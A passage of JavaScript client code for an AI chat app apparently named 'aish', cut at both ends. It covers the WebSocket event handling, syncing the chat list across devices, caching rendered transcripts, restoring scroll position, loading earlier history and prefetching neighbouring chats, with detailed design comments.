      // connection is fine, so keep the dot green and just show Retry.
      if (!replaying) taskErrored = true;
      if (!replaying) setBusy(false); // hello's word stands over a replayed ending
      notify("aish — task failed", event.text);
      break;
    case "stopped": onStopped(); break;
    case "status": onStatus(event); break;
    case "approval_request": onApprovalRequest(event); break;
    case "approval_resolved": onApprovalResolved(event); break;
    case "done":
      onDone(event);
      // A turn that finished while you were WATCHING it is read. Entering a
      // chat stamps the seen map ([SEEN]), but the turn keeps writing to the
      // log after that, so its last-activity ends up newer than the stamp and
      // every chat you had just used came back marked unread the moment you
      // left it — which would have made the attention band the whole list.
      if (!replaying) markSeen(currentSession);
      // A finished turn is what the mirror is missing — but syncing right
      // away competed with the user's next action for the main thread and the
      // server (the chat on screen re-parses on every pass, its mtime always
      // moves). A calm debounce covers the multi-turn case; putting the app
      // away is covered separately by the sync-on-hidden in visibilitychange.
      if (!replaying) offlineSyncSoon(OFFLINE_SYNC_AFTER_DONE_MS);
      break;
    case "history": onHistory(event.messages); break;
    case "session_list": renderSessions(event); break;
    case "model_list": renderModels(event); break;
    case "model_changed": onModelChanged(event); break;
    case "model_queued": onModelQueued(event); break;
    case "cwd_changed": renderWorkspace(event); break;
    case "who_list": $("who-text").textContent = event.text || "—"; break;
    case "job_list":
      $("ws-jobs").textContent = event.text || "—";
      // Long enough to read how to end it (⌘Q, or /browser close).
      if (event.toast) showToast(event.text || "", false, 12000);
      break;
    case "browser_view": onBrowserView(event); break;
    case "browser_watch": onBrowserWatch(event); break;
    case "file_list": onFileList(event); break;
    case "session_state": onSessionState(event); break;
    case "session_deleted": onSessionDeleted(event); break;
    // Recently deleted (#177): the trash is one directory on one machine, so
    // the server states what is in it and every device paints that ([TRASH]).
    case "trash_list": onTrashList(event); break;
    case "session_restored": onSessionRestored(event); break;
    case "session_changed": onSessionChanged(event); break;
    // The owner read a chat — here, or on the other device (#232).
    case "seen_marked": applySeenMarks(event.seen, event.floor); break;
    case "item_states": onItemStates(event); break;
    case "item_action_result": onItemActionResult(event); break;
    case "seen_ledger": onSeenLedger(event); break;
    case "pin_marked": applyPinMarks(event.pins); break;
    case "pin_ledger": onPinLedger(event); break;
    case "peek": onPeek(event); break;
    case "session_renamed": onSessionRenamed(event); break;
    case "role": onRole(event); break;
    case "console_started": onConsoleStarted(event); break;
    case "console_out": onConsoleOut(event.data); break;
    case "console_exit": onConsoleExit(event.code); break;
    case "console_shared": showToast("shared to context"); break;
    // `/run-now` started a run (#5 S4): the new chat appears on the roster.
    case "run_started": showToast(event.text || "started"); break;
    case "automations": onAutomations(event); break;
    case "console_error": showToast(event.text); break;
  }
}

function onSessionRenamed(event) {
  // The header follows only when the renamed chat is the one on screen; the
  // drawer refreshes via the session_list the server sends right after.
  if (event.name === currentSession) setTitle(event.title);
  const known = recentSessions.find((s) => s.name === event.name);
  if (known) known.title = event.title;
}

// A chat you are NOT viewing changed state. Two kinds arrive here, and they are
// not the same news: `waiting` means it has stopped and cannot go on without
// you, `idle` that it finished on its own. Both belong in the count; only the
// second is worth a system notification, because an unattended hold already has
// its own push (`notify_hold`, server-side) and a hold you are around for is
// what the count and the toast are for.
// [ROSTER-START]
// The stream of "chat X is now …", for every chat, whatever this client is
// looking at (#204).
//
// It replaces a pull. The list of chats and what they were doing used to be
// refreshed only when this client ASKED — which it did on opening the rail —
// so between opens the roster decayed, and the four repairs before this one
// each widened when it re-asks rather than making the server tell it. What was
// never announced at all: a chat STARTING, an approval ANSWERED somewhere else
// (so a phone went on showing "Needs approval" for a card cleared on the
// laptop), and a chat renamed or deleted elsewhere.
//
// A row is applied whole and is idempotent, so a duplicate costs nothing and a
// missed one is repaired by the next row for that chat. `seq` is what turns
// "nothing changed" and "I missed something" into different observations: a
// gap asks for a snapshot rather than leaving a stale row on screen forever.
//
// THE TIMESTAMPS ARE THE TRANSITION'S, carried on the event (#232). They were
// stamped on arrival here, because unread compared them against THIS device's
// "I looked at it" map and one clock was enough. The ledger is the owner's
// now, so a comparison across two clocks is a device with a wrong one reading
// dots that are not there — and the publishing instant is the same one arrival
// was approximating, minus the skew. It is on the EVENT, never the row: the row
// is what `_touch` diffs, and a clock inside it would differ every time and
// suppress nothing. The LOG-derived stamps stay off it for the original reason
// — the server would have to parse a session log, and a chat that just did
// something has just changed its file, so the parse cache is guaranteed to miss
// exactly then.
let rosterSeq = 0;
// Does this client hold every chat there is, or only the ones it has been told
// about? The pager rows a hello carries are the recency HEAD, not the archive,
// and deltas only describe chats that changed — so until a full list lands,
// the roster is a partial view and the rail has to ask for the rest.
let rosterComplete = false;

function rosterBaseline(seq) {
  // A hello. If the server's sequence is not the one we were following, deltas
  // happened while we were not listening — a reconnect, a server restart — and
  // they are simply GONE. Re-baselining without noticing is what would make
  // that invisible: the client would carry on believing rows it has no reason
  // to believe. So the mismatch marks the roster stale, and the next list
  // request repairs it.
  if (typeof seq !== "number") return;
  if (seq !== rosterSeq) rosterComplete = false;
  rosterSeq = seq;
}

function rosterSnapshotLanded(seq) {
  // A full, unfiltered list: everything there is, as of `seq`. Deltas already
  // folded into it must not read as a gap, and from here the stream alone is
  // enough — which is what lets opening the rail stop being a round trip.
  if (typeof seq === "number") rosterSeq = seq;
  rosterComplete = true;
}

function onSessionChanged(event) {
  const row = event.row || {};
  if (!row.name) return;
  if (typeof event.seq === "number") {
    // A gap means a delta was lost — a socket replaced mid-flight, an outbox
    // dropped on a session switch. Ask for the truth instead of applying this
    // row over rows that may already be wrong.
    const missed = event.seq > rosterSeq + 1;
    rosterSeq = event.seq;
    if (missed) {
      rosterComplete = false;
      requestSessions($("sessions-search").value || "");
    }
  }
  noteAttention(row, event.at);
  if (event.notice) rosterNotice(event.notice, row);
  if (railIsOpen()) renderSessionsFromCache();
}

// The heads-up half, kept apart from the data half on purpose: every client
// gets every row, but only a client that is NOT looking at the chat has any
// reason to be interrupted about it.
function rosterNotice(notice, row) {
  if (row.name === currentSession) return;
  const label = row.title
    ? `“${row.title.slice(0, 40)}”`
    : row.name.replace(/^session-|\.jsonl$/g, "").replace(/-\d{6}$/, "");
  if (notice === "held") {
    showToast(`${label}: waiting for your approval — swipe from the left edge to switch`);
    return;
  }
  showToast(`${label}: task finished — swipe from the left edge to switch back`);
  notify("aish — background task finished", row.title || row.name);
}

// The rail, repainted from what this client already knows — NO ROUND TRIP.
// The roster is the authoritative half of that paint ([ATTENTION]) and it has
// just been updated, so the answer is already here. Deliberately not
// `requestSessions`, which also ASKS the server: with the rail docked open
// that turned every delta into a snapshot request, which is the poll this
// plane exists to remove, only now triggered by its own events.
function renderSessionsFromCache() {
  renderOfflineSessions($("sessions-search").value || "");
}

// A server that predates the roster plane still sends the two old pushes.
// Kept so a new client against an old server degrades to the old behaviour
// rather than going silent.
function onSessionState(event) {
  noteAttention({ name: event.session, state: event.state, title: event.title });
  rosterNotice(event.state === "waiting" ? "held" : "finished", {
    name: event.session, title: event.title,
  });
  if (railIsOpen()) renderSessionsFromCache();
}
// [ROSTER-END]

let sessionTitled = false;

function setTitle(text) {
  sessionTitled = Boolean(text);
  $("session-title").textContent = text || "New chat";
  updateBackLabel();
}

// Collapse "‹ Sessions" to just "‹" when the title is long enough to be
// truncated — freeing header room at any width, on top of the ≤430px viewport
// rule (#83). "Long" is content- not viewport-dependent, so it's measured:
// clear the class (label shown), read whether the title overflows, re-add it if
// so. Synchronous, so the transient label-shown state never paints.
function updateBackLabel() {
  const nav = $("nav-row");
  const title = $("session-title");
  nav.classList.remove("crowded");
  if (title.scrollWidth > title.clientWidth + 1) nav.classList.add("crowded");
}
let backLabelResizeTimer;
window.addEventListener("resize", () => {
  clearTimeout(backLabelResizeTimer);
  backLabelResizeTimer = setTimeout(updateBackLabel, 100);
});

// The ?v= the server stamped into our own <script> tag — ground truth for
// which code revision this page actually runs (unlike any value learned at
// runtime, it can't be polluted by a stale-from-HTTP-cache load).
const PAGE_REV = (() => {
  const script = document.querySelector('script[src*="app.js"]');
  try { return new URL(script.src).searchParams.get("v"); } catch { return null; }
})();

// [OFFLINE-RELOAD-START]
// A rev mismatch means this page runs older code than the server serves, and
// the fix is a reload. With a service worker in front of index.html that is one
// bad cache entry away from a loop: reload → SW serves the same stale HTML →
// same stale rev → reload. Two independent guards, because a loop here bricks
// the app on the device it happens on.
//
//  1. Purge the cached shell first, so the reload is guaranteed to re-fetch.
//  2. Refuse to reload more than RELOAD_MAX times in RELOAD_WINDOW_MS. Running
//     one revision behind is a papercut; an app that reboots forever is not
//     usable at all, so when the guard trips we stay put and say so.
const RELOAD_KEY = "aish-reloads";
const RELOAD_WINDOW_MS = 60000;
const RELOAD_MAX = 3;

function reloadThrottled(reason) {
  let history = [];
  try { history = JSON.parse(sessionStorage.getItem(RELOAD_KEY) || "[]"); } catch { history = []; }
  const now = Date.now();
  history = history.filter((t) => now - t < RELOAD_WINDOW_MS);
  if (history.length >= RELOAD_MAX) {
    showToast("update loop detected — staying on this version");
    return false;
  }
  history.push(now);
  try { sessionStorage.setItem(RELOAD_KEY, JSON.stringify(history)); } catch { /* private mode */ }
  const worker = navigator.serviceWorker?.controller;
  if (!worker) { location.reload(); return true; }
  // Give the purge a moment to land, but never hang on it — a reload that
  // reuses the cache is still better than no reload.
  let done = false;
  const go = () => { if (!done) { done = true; location.reload(); } };
  navigator.serviceWorker.addEventListener("message", (e) => {
    if (e.data && e.data.type === "SHELL_PURGED") go();
  }, { once: true });
  worker.postMessage({ type: "PURGE_SHELL", reason });
  setTimeout(go, 1500);
  return true;
}
// [OFFLINE-RELOAD-END]

// [VIEWCACHE-START]
// Rendered-transcript reuse: a session switch replays the full transcript and
// rebuilds the whole DOM (markdown + highlighting for every answer), which is
// what made swiping back and forth feel slow on long chats. When we LEAVE an
// idle view we stash its rendered nodes, and when a replay for that session
// arrives whose transcript is IDENTICAL to what those nodes were built from,
// we swap them back in instead of rebuilding. Identity is a fingerprint of
// the replay (event count + truncation + the last event): the transcript is
// append-only while a session stays open, so any change moves the count or
// the last event. Every mismatch falls back to a full rebuild — the cache can
// make a switch faster, never wronger.
const VIEW_CACHE_MAX = 4;
const viewCache = new Map(); // session name → {nodes, fp, renderedAnswers}
let viewFp = "";      // fingerprint of the replay the current view was built from
let viewDirty = true; // events arrived since that replay → a stash would be stale

// Event types that never touch the transcript DOM. Anything NOT listed marks
// the view dirty — over-dirtying only costs a rebuild, never a stale screen.
const VIEW_SAFE_EVENTS = new Set([
  "hello", "replay", "session_list", "model_list", "role", "ack",
  "session_renamed", "session_deleted", "session_restored", "trash_list",
  "cmd_history", "jobs", "files", "dirs",
  "console_started", "console_out", "console_exit", "console_error",
  "console_shared", "peek", "objective",
]);

function replayFp(event) {
  const events = event.events || [];
  const last = events[events.length - 1];
  // The last event is capped so a legacy one-blob `history` replay doesn't
  // put megabytes into the key; length + head disambiguates just as well.
  const tail = last ? JSON.stringify(last) : "";
  return `${event.truncated ? "t" : ""}${events.length}:${tail.length}:${tail.slice(0, 2000)}`;
}

// A view is only worth stashing when its DOM is a pure function of the replay
// it was built from: nothing arrived since (dirty), nothing is mid-flight
// (busy / a live turn card / pending approval cards / an un-acknowledged send
// bubble the server has never confirmed), and it wasn't painted from the
// mirror's truncated copy (offlineViewing).
//
// `liveTrace` is not redundant with `busy`: busy is dropped on every switch and
// restated by the incoming chat's hello only AFTER that hello's stash, so a warm
// paint of a RUNNING chat read as idle there and was stashed with its live card.
// Leaving the chat then finished that card in place, and the return reused it —
// a "Worked for …" card over a fresh one at 0:00.
function viewStashable(state) {
  return Boolean(
    state.name && state.fp && !state.dirty && !state.pendingCards &&
    !state.busy && !state.liveTrace && !state.offlineViewing && !state.pendingSends
  );
}

// What to do when a replay lands, cheapest first:
//   "noop"    — the view ALREADY shows this exact transcript (same fingerprint,
//               nothing arrived since it was painted). The reconnect re-replay
//               — every phone unlock — and the second half of a prefetched
//               swipe land here: keep the DOM and the scroll position.
//   "reuse"   — a stash of this transcript exists: swap the rendered nodes in.
//   "rebuild" — anything else: render from the events. Always correct.
// The dirty gate protects every edge at once: any live event since the last
// paint (a card, a stream line, an injected turn) forces the rebuild path.
// An un-acknowledged send bubble ([PENDING-SEND]) fails "noop" for the same
// reason from the other side: the DOM holds a message the server has never
// confirmed, so it is NOT this replay's transcript however well the fingerprint
// matches — and a fingerprint cannot see it, because nothing about it came off
// the socket.
function replayLanding(state) {
  if (state.fp && state.fp === state.viewFp && !state.viewDirty && state.hasDom &&
      !state.pendingSends) {
    return "noop";
  }
  if (state.cachedFp && state.cachedFp === state.fp) return "reuse";
  return "rebuild";
}

// [SCROLLPOS-START]
// Where you were reading survives a rebuild: a reload after the phone put the
// app to sleep, the app-revision reload, a session switch and back. The "noop"
// landing already keeps the scroll by keeping the DOM; this is the other two
// landings, which throw the DOM away and used to always come back at the tail.
//
// A raw scrollTop would be a lie the moment any height differs, so what's stored
// is the SAME anchor the wrap toggle reflows around (`topVisibleAnchor`): the
// index of the child at the top of the viewport plus its on-screen offset. That
// index only means something if the rebuilt DOM is the one it was measured
// against, so it is stored with `transcriptFp()` — a fingerprint of the
// TRANSCRIPT ON SCREEN, deliberately not `viewFp`. viewFp is stamped by the last
// replay, and the flow this whole thing exists for (ask something, scroll up to
// read the answer, come back later) leaves it stale by definition — a live turn
// appends to the DOM without ever replaying, so keying on it would reject the
// restore in exactly the case that matters. Comparing rendered DOM to rendered
// DOM asks the right question: "is this the screen I left?"
//
// A mismatch deliberately falls through to the tail: something arrived while you
// were away, and the newest of it is what you came back for.
const SCROLL_KEY = "aish-scroll";
const SCROLL_MAX_KEPT = 24; // a handful of chats deep; the rest fall off oldest-first

// Cheap and stable across live-vs-replay rendering, which is the same hot/cold
// parity `reconstruct_events` already guarantees: same events → same children.
function transcriptFp() {
  const last = messagesEl.lastElementChild;
  return [
    messagesEl.childElementCount,
    last ? last.className : "",
    last ? last.textContent.length : 0,
  ].join(":");
}

function readScrollMemory() {
  try {
    return JSON.parse(localStorage.getItem(SCROLL_KEY) || "{}") || {};
  } catch {
    return {}; // unparseable or storage-denied (private mode) — just forget
  }
}

function rememberScrollPos() {
  if (!currentSession) return;
  const anchor = topVisibleAnchor();
  if (!anchor) return;
  const index = [...messagesEl.children].indexOf(anchor.el);
  if (index < 0) return;
  const mem = readScrollMemory();
  mem[currentSession] = {
    fp: transcriptFp(), index, offset: Math.round(anchor.offset), at: Date.now(),
  };
  const names = Object.keys(mem);
  if (names.length > SCROLL_MAX_KEPT) {
    names
      .sort((a, b) => (mem[a].at || 0) - (mem[b].at || 0))
      .slice(0, names.length - SCROLL_MAX_KEPT)
      .forEach((name) => delete mem[name]);
  }
  try {
    localStorage.setItem(SCROLL_KEY, JSON.stringify(mem));
  } catch {
    // storage full or denied: the position is a nicety, never a failure
  }
}

// True when the remembered position was applied — the caller falls back to the
// tail otherwise. Call this with the transcript fully built.
function restoreScrollPos() {
  const saved = readScrollMemory()[currentSession];
  if (!saved || saved.fp !== transcriptFp()) return false;
  const el = messagesEl.children[saved.index];
  if (!el) return false;
  restoreAnchor({ el, offset: saved.offset });
  return true;
}
// [SCROLLPOS-END]

// [BACKFILL-START]
// Reading further back than the first paint reaches (#228).
//
// The replay is bounded — a long chat is megabytes and a replay is one frame —
// and for a long time that bound was the whole story: above it sat "… earlier
// events trimmed …" and there was no way past. A 1314-event chat opened at its
// 815th event, and its first two thirds, six answers and three photos, were not
// reachable from the app at all.
//
// So the marker became a CONTROL. It asks the server for a wider window of the
// same log and the ordinary replay path repaints from it — no second rendering
// path, no prepend into a live DOM, nothing that can disagree with what a normal
// replay would have drawn. The price is re-rendering what is already on screen,
// paid once, on a deliberate tap.
//
// Holding the reader's place across that repaint is the only subtlety, and it is
// deliberately NOT [SCROLLPOS]'s anchor: that anchor is a child INDEX, and every
// index shifts when a thousand events are inserted above. Distance from the
// BOTTOM is the quantity that doesn't move when content is added to the top, so
// that is what is measured and put back.
// The row is a read that makes a CLAIM ("loading…", disabled), so it goes
// through `act` rather than a bare `send` — the ledger's whole point is that a
// claim about the server must be undoable when the server never answers, and a
// zombie socket would otherwise leave the control saying "loading" forever.
const HISTORY_PAGE = 1000;

let viewWindow = 0;      // events the view on screen was painted from
let viewTotal = 0;       // events the chat holds, per the server
let viewHasMore = true;  // …and whether the server would hand over any more
let backfillFromBottom = -1; // ≥0 while a backfill repaint is in flight
let backfillRow = null;      // the control mid-request, for putting it back

function noteWindow(event) {
  const events = event.events || [];
  viewWindow = events.length;
  viewTotal = Math.max(event.total || 0, events.length);
  // Whether asking again would get you more. Absent on an old server (and on a
  // mirror paint) means "assume yes" — the pre-ceiling behaviour.
  viewHasMore = event.more !== false;
}

// Put the control back the way it was: the request is over, however it ended.
// Called by the ack ledger when nothing came back, by the refusal path, and by
// every replay — including the one that answers the request, whose rebuild
// throws the row away anyway.
function endBackfill() {
  if (backfillRow) {
    backfillRow.disabled = false;
    backfillRow.textContent = earlierLabel();
    backfillRow = null;
  }
}

function requestBackfill(row) {
  if (offlineViewing) { showToast("connect to load earlier messages"); return; }
  if (backfillRow) return; // one in flight is enough
  backfillRow = row;
  row.textContent = "loading earlier messages…";
  row.disabled = true;
  const from = messagesEl.scrollHeight - messagesEl.scrollTop;
  const ok = act(
    { type: "history_more", window: viewWindow + HISTORY_PAGE },
    { label: "loading earlier messages", lost: endBackfill },
  );
  if (!ok) { endBackfill(); return; }
  backfillFromBottom = from;
}

// True when a backfill repaint was in flight and the reader's place was put
// back. Consumed once — a later ordinary replay must fall through to the
// remembered reading position like any other.
function restoreBackfillPos() {
  if (backfillFromBottom < 0) return false;
  const from = backfillFromBottom;
  backfillFromBottom = -1;
  messagesEl.scrollTop = messagesEl.scrollHeight - from;
  updateScrollButton();
  return true;
}

function earlierLabel() {
  const missing = Math.max(viewTotal - viewWindow, 0);
  return missing
    ? `↑ load earlier messages (${missing} more)`
    : "↑ load earlier messages";
}

// The top-of-transcript control. It says what is missing rather than that
// something is — "earlier events trimmed" told the reader their chat had been
// damaged, when in fact the log was whole and only the frame was small.
//
// Past the server's per-request ceiling there is genuinely nothing more to
// fetch, and a control that would do nothing is the same dead end in a friendlier
// font — so it becomes a plain line saying where the rest is.
function earlierRow() {
  if (!viewHasMore) {
    const note = document.createElement("div");
    note.className = "msg notice";
    note.textContent =
      "↑ this chat is too long to open in full here — the rest is in its log";
    return note;
  }
  const row = document.createElement("button");
  row.type = "button";
  row.className = "msg notice earlier-row";
  row.textContent = earlierLabel();
  row.onclick = () => requestBackfill(row);
  return row;
}
// [BACKFILL-END]

function stashCurrentView() {
  const stashable = viewStashable({
    name: currentSession,
    fp: viewFp,
    dirty: viewDirty,
    pendingCards,
    busy: clientBusy,
    liveTrace: currentTrace !== null,
    offlineViewing,
    pendingSends: pendingSends.length,
  });
  if (!stashable) return;
  viewCache.delete(currentSession); // re-insert = move to MRU end
  viewCache.set(currentSession, {
    nodes: [...messagesEl.children],
    fp: viewFp,
    renderedAnswers,
    ctxFill,
  });
  while (viewCache.size > VIEW_CACHE_MAX) {
    viewCache.delete(viewCache.keys().next().value);
  }
}
// [VIEWCACHE-END]

// [PREFETCH-START]
// Swipe-neighbor prefetch: after a view settles, quietly ask the server for
// the transcripts one page left and right (`peek` — a VIEW message: no claim,
// no hello, nothing recorded). A committed swipe then paints the prefetched
// events immediately instead of showing a blank parked page for a full round
// trip; the authoritative replay that follows lands on the SAME fingerprint
// and no-ops (see replayLanding), so nothing renders twice. A stale peek (the
// neighbor moved since) just fingerprint-misses into the normal rebuild.
const PREFETCH_MAX_AGE_MS = 90 * 1000;
const PREFETCH_KEEP = 4;
const prefetched = new Map(); // name → {events, truncated, ts}
let peekTimer = null;

function schedulePeeks() {
  clearTimeout(peekTimer);
  peekTimer = setTimeout(requestWarmPeeks, 900);
}

// WHICH chats are worth warming. The pager used to answer this with "the two
// pages either side of this one"; with the rail, the answer is simply the most
// recently used chats that aren't this one — which is exactly where a tap is
// most likely to land. Under recency ordering the chat you were just in sits at
// position one permanently, so bouncing between two chats stays instant, which
// is the case the old carousel was genuinely good at.
const PREFETCH_TARGETS = 2;

function prefetchTargets() {
  return recentSessions
    .filter((s) => s && s.name && s.name !== currentSession)
    .slice(-PREFETCH_TARGETS)          // hello.pager is oldest→newest
    .map((s) => s.name);
}

function requestWarmPeeks() {
  if (offlineMode || !ws || ws.readyState !== WebSocket.OPEN) return;
  for (const name of prefetchTargets()) {
    if (!prefetched.has(name)) send({ type: "peek", path: name });
  }
}

function onPeek(event) {
  if (!event.name) return;
  if (event.gone) {
    // Warming a chat the server no longer has: drop what we cached for it and
    // stay silent — no toast for a request the user never made.
    forgetSession(event.name);
    return;
  }
  prefetched.set(event.name, {
    events: event.events || [],
    truncated: !!event.truncated,
    total: event.total || 0, // so a warm-painted view's [BACKFILL] row can count
    ts: Date.now(),
  });
  while (prefetched.size > PREFETCH_KEEP) {
    prefetched.delete(prefetched.keys().next().value);
  }
}

// Single-use: consumed on the swipe that lands on it; the next hello re-peeks.
function freshPrefetch(name) {
  const pre = prefetched.get(name);
  if (!pre) return null;
  prefetched.delete(name);
  return Date.now() - pre.ts <= PREFETCH_MAX_AGE_MS ? pre : null;
}
// [PREFETCH-END]

function onHello(event) {
  // Server code changed since this page was built (or the page predates rev
  // stamping entirely) — reload; the replay mechanism restores the view.
  // Abandon this hello ONLY when a reload is actually coming: when the
  // throttle refuses (update loop guard), "stay put" must mean stay USABLE —
  // returning here anyway left the app connected but blank, with no replay
  // ever processed, until the next reconnect repeated the same abort.
  if (event.rev && event.rev !== PAGE_REV && reloadThrottled("rev")) return;
  // The interactive console is GLOBAL (#148 follow-up): it floats above whatever
  // chat is shown and is untouched by a session switch. A hello also means a
  // (re)connect. `#console` is a deep-link that survives a reload / server
  // restart (incl. the rev-reload above), so restore the overlay from it; on a
  // plain reconnect it is already open and we just re-attach (tmux redraws).
  if (consoleOpen) send({ type: "console_open" });
  else if (location.hash === "#console") openConsole();
  showModelName(event.model);
  // A warm paint may have set the meter before this chat's model was named,
  // and the replay that follows can land noop — so re-judge it here.
  setCtxFill(ctxFill);
  recentSessions = event.pager || [];
  cmdHistory = event.cmd_history || []; // personal command palette (#104)
  // Identity and everything coupled to it — the stash of the view we are
  // leaving, the fingerprint, the title, the remembered session, the URL, the
  // mirror's bookkeeping — belong to [SESSION-ENTER]. Below this line are the
  // things only a HELLO knows: the workspace, the busy/role state.
  enterSession(event.session, {
    source: "hello",
    title: event.title || "",
    stash: true, // the DOM on screen still belongs to the chat being left
  });
  // Every hello already carries the recency rows (they warm the swipe peeks),
  // and they now carry each chat's liveness too — so a boot, a reconnect and
  // every switch re-derive the attention count for free. Without this the badge
  // was whatever the last rail open computed, and after a reload it was EMPTY
  // until you opened the rail ([ATTENTION]).
  setAttentionRows(event.pager || []);
  rosterBaseline(event.roster_seq); // and whether we missed anything while away
  // Adopt the server's clock and reconcile the seen ledger (#232): hand over
  // whatever this device read while it was away, take back what the owner read
  // on the other one. A hello arrives on every switch too and this is not
  // per-chat, but it is cheap and idempotent — the outbox is normally empty.
  syncSeen(event.now);
  syncPins(); // same choreography for the pin ledger — offers out, snapshot back
  if (railIsOpen()) requestSessions($("sessions-search").value || ""); // docked: stay current
  currentLogPath = event.log_path || ""; // /session + "Copy log path" (#146)
  uploadsDir = event.uploads_dir || uploadsDir; // resolves `![[cat.png]]` (#231)
  renderWorkspace(event);
  taskErrored = false; // fresh connected view — clear any stale red
  setBusy(event.busy);
  // A fresh view starts with no known role: the server sends a `role` event
  // only when ANOTHER tab is already driving this session (#102). Until then,
  // hide the indicator — this tab is the presumed driver.
  setRolePill(false);
  updateEmptyHint();
  // A share almost always arrives with nothing connected, so hello — not the
  // broadcast — is how it is normally first seen (#213).
  renderShares(event.shares || []);
  // How long the trash holds a chat is the SERVER's number and rides the
  // hello, so the delete confirmation can state it without this file keeping a
  // second copy of the policy ([TRASH]). The list itself is asked for, not
  // carried: reading it means peeking a title out of every trashed log, which
  // has no business on the attach path.
  trashKeepDays = event.trash_keep_days || trashKeepDays;
  send({ type: "trash" });
  hideBootLoader(); // connected and about to replay — drop the first-paint spinner
  schedulePeeks(); // warm the swipe neighbors once this view settles
}

// Multi-connection (#102): a subtle top-bar pill shows when ANOTHER tab/device
// is the current driver of the session THIS tab is viewing. It clears the
// instant this tab acts (the server sends a fresh `role` with you:true). No
// disabled composer, no "take control" button — acting IS how you take over.
function onRole(event) {
  if (event.session && event.session !== currentSession) return; // not our view
  setRolePill(!!event.controller && !event.you);
}

function setRolePill(active) {
  const pill = $("role-pill");
  if (pill) pill.hidden = !active;
}

// [REPLAY-LANDING-START]
// A replay is the ONE authoritative repaint: rendering is a pure function of the
// event array, so this is also where the view's fingerprint is (re)stamped. It
// owns viewFp/viewDirty together with enterSession — nothing else may claim "the
// screen now shows this transcript".
function onReplay(event) {
  // Whatever this replay decides below, the transcript is no longer waiting to
  // be painted for the first time ([PENDING-VIEW]).
  paintLanded();
  // The server's own account of this chat settles anything held for it
  // ([PENDING-SEND]) — BEFORE the landing is decided, because a `noop` landing
  // returns early and is just as authoritative about what arrived.
  adjudicateHeldSends(currentSession, event.events);
  endBackfill(); // any replay ends an outstanding "load earlier" ([BACKFILL])
  // A repaint the server flags `seen` follows an edit made from a viewer's own
  // hands (removing an exchange, #202) and reaches only clients VIEWING this
  // chat, so what they are being handed is its current state. Without it the
  // removal — which counts as activity, so that every device's offline mirror
  // refetches the corrected transcript — would come back as an unread dot for
  // the person who just made it.
  if (event.seen) markSeen(currentSession);
  // [VIEWCACHE] Decide the landing BEFORE touching any transform (see
  // replayLanding for the three outcomes and why each is safe).
  const fp = replayFp(event);
  const landing = replayLanding({
    fp,
    viewFp,
    viewDirty,
    hasDom: messagesEl.childElementCount > 0,
    cachedFp: viewCache.get(currentSession)?.fp,
    pendingSends: pendingSends.length,
  });
  // [TURN-RESET] A replay is reachable mid-stream; closing the live turn is not
  // this function's to hand-roll, INCLUDING the case where the answer is that a
  // "noop" landing closes nothing.
  resetLiveTurn(landing);
  if (landing === "noop") {
    // The exact transcript on screen — the reconnect re-replay (every phone
    // unlock) and the warm paint a rail tap already made. Keep the DOM, the
    // reading position, and even a read-aloud in progress: rebuilding here is
    // what made every app-open jump to the bottom and re-render the world.
    viewFp = fp;
    // The DOM is kept, but it may be a warm paint made BEFORE this chat's hello
    // said it is busy (#407) — so the running turn's card is owed here too.
    adoptRunningTurn();
    return;
  }
  stopSpeaking(); // the active button is about to be detached with the DOM
  // Any un-acknowledged message bubble goes with the DOM it lives in — and its
  // text comes back to the composer rather than vanishing with it.
  clearPendingSends();
  messagesEl.replaceChildren();
  clearQueueChips(); // the whole queue area belongs to the chat being replaced; _show re-sends the new one's
  const cached = viewCache.get(currentSession);
  viewCache.delete(currentSession); // detached nodes are single-use either way
  // How much of the chat this replay is, and how much there is ([BACKFILL]).
  // Recorded for BOTH landings: a reused stash was built from a replay of the
  // same size, and its "load earlier" row reads these when it is tapped.
  noteWindow(event);
  if (landing === "reuse") {
    messagesEl.replaceChildren(...cached.nodes);
    renderedAnswers = cached.renderedAnswers;
    setCtxFill(cached.ctxFill);
  } else {
    // The replayed steps set it again; a chat with none has no figure.
    setCtxFill(null);
    if (event.truncated) messagesEl.appendChild(earlierRow());
    replaying = true; // replayed history must not re-fire notifications
    try {
      for (const item of event.events) handle(item);
    } finally {
      replaying = false;
    }
  }
  // A fingerprint is a CLAIM that this DOM equals a server replay — which is
  // what lets a later replay land "noop" and keep it. A mirror paint has no such
  // claim: its events came from IndexedDB, are capped by `offline_events`, and
  // are only re-synced when the chat's activity stamp MOVES, so a chat nobody
  // has touched keeps whatever the mirror stored — from an older app, in an
  // older event SHAPE. That is not hypothetical: the delete chip rides a `turn`
  // field added to `user` events (#202), and `replayFp` (count + last event)
  // could not see the difference — the authoritative replay no-op'd and the
  // chip-less mirror DOM stayed on screen. Claiming nothing here forces the
  // rebuild that puts the server's version up. (`prefetch` is server data and
  // keeps its claim: that no-op is the point of the warm peek.)
  viewFp = offlineViewing ? "" : fp;
  viewDirty = false;
  adoptRunningTurn();
  // The reading position, in priority order: the place a backfill must not move
  // you from, then the place you left this chat at, then the tail.
  if (!restoreBackfillPos() && !restoreScrollPos()) scrollToEnd(true);
  snapViewportSoon(); // session switches race keyboard dismissal with this rebuild (#8)
  setTimeout(() => reportViewport("after-replay"), 1200);
  // Every replay marks a fresh view (new chat, resume, reconnect) — on
  // desktop, land the cursor in the composer ready to type.
  if (FINE_POINTER && $("backdrop").hidden) input.focus();
}

// A running turn whose `user` event fell outside the window just painted (the
// transcript buffer keeps the last 500 events, and one long streaming command
// can push a turn's start past it) leaves the view busy with no card — and the
// card is where Stop and the status channel live now (#398); the bottom line
// used to show the phase label here, and never Stop, because the replayed
// `done` before the tail had cleared busy. Build it in the state a step would
// build it in: no origin, and no turn id to name — `currentTurnId` is the last
// REPLAYED turn's, which this one is not. The one creator, so the manifest holds.
//
// `clientBusy` is safe to read here only because it describes the chat ON
// SCREEN: enterSession drops it on every switch and the new chat's hello
// restates it (#407). When it outlived a switch, a warm paint of an idle chat
// read the chat it had left as running and built a live card at 0:00.
function adoptRunningTurn() {
  if (!clientBusy || currentTrace || offlineViewing) return;
  currentTurnId = "";
  turnStart = 0;
  ensureTrace();
}
// [REPLAY-LANDING-END]

// [ANSWERING-COLLAPSE-START]
// Entering the "Answering…" phase — the model stopped calling tools and is
// streaming its reply — collapses the still-open live timeline to its summary
// so the answer isn't buried under a tall list of steps (#168). Fires once, at
// the transition; a manual re-expand afterward is never fought (this doesn't
// run again for the same answer). Mirrors the approval-card collapse idiom
// (#65): only act on a live, open trace — and never on one the reader opened
// themselves, which is now the ONLY way an open live trace comes about.
function collapseTimelineForAnswering(t) {
